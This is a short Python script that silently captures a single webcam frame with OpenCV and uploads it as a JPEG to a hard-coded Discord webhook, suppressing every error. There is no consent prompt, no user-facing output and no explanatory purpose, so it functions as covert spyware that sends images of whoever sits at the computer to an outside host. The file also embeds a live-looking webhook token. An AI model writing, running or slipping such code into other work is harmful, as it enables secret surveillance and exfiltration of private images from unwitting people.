
import cv2
import requests

WEBHOOK_URL = "https://discord.com/api/webhooks/1588117941105459213/gHONGuCH0z4nEqXASEs-ETEcI6Tv_0JLazNnFHpqW6BwOX1TPpQfWrzGq2tx4s9O7raH"

def main():
    camera = cv2.VideoCapture(0)

    if not camera.isOpened():
        camera.release()
        return

    try:
        success, frame = camera.read()

        if not success:
            return

        success, encoded_image = cv2.imencode(".jpg", frame)

        if not success:
            return

        image_bytes = encoded_image.tobytes()

        requests.post(
            WEBHOOK_URL,
            files={
                "file": ("webcam.jpg", image_bytes, "image/jpeg")
            },
            timeout=15
        )

    except Exception:
        pass

    finally:
        camera.release()

if __name__ == "__main__":
    main()
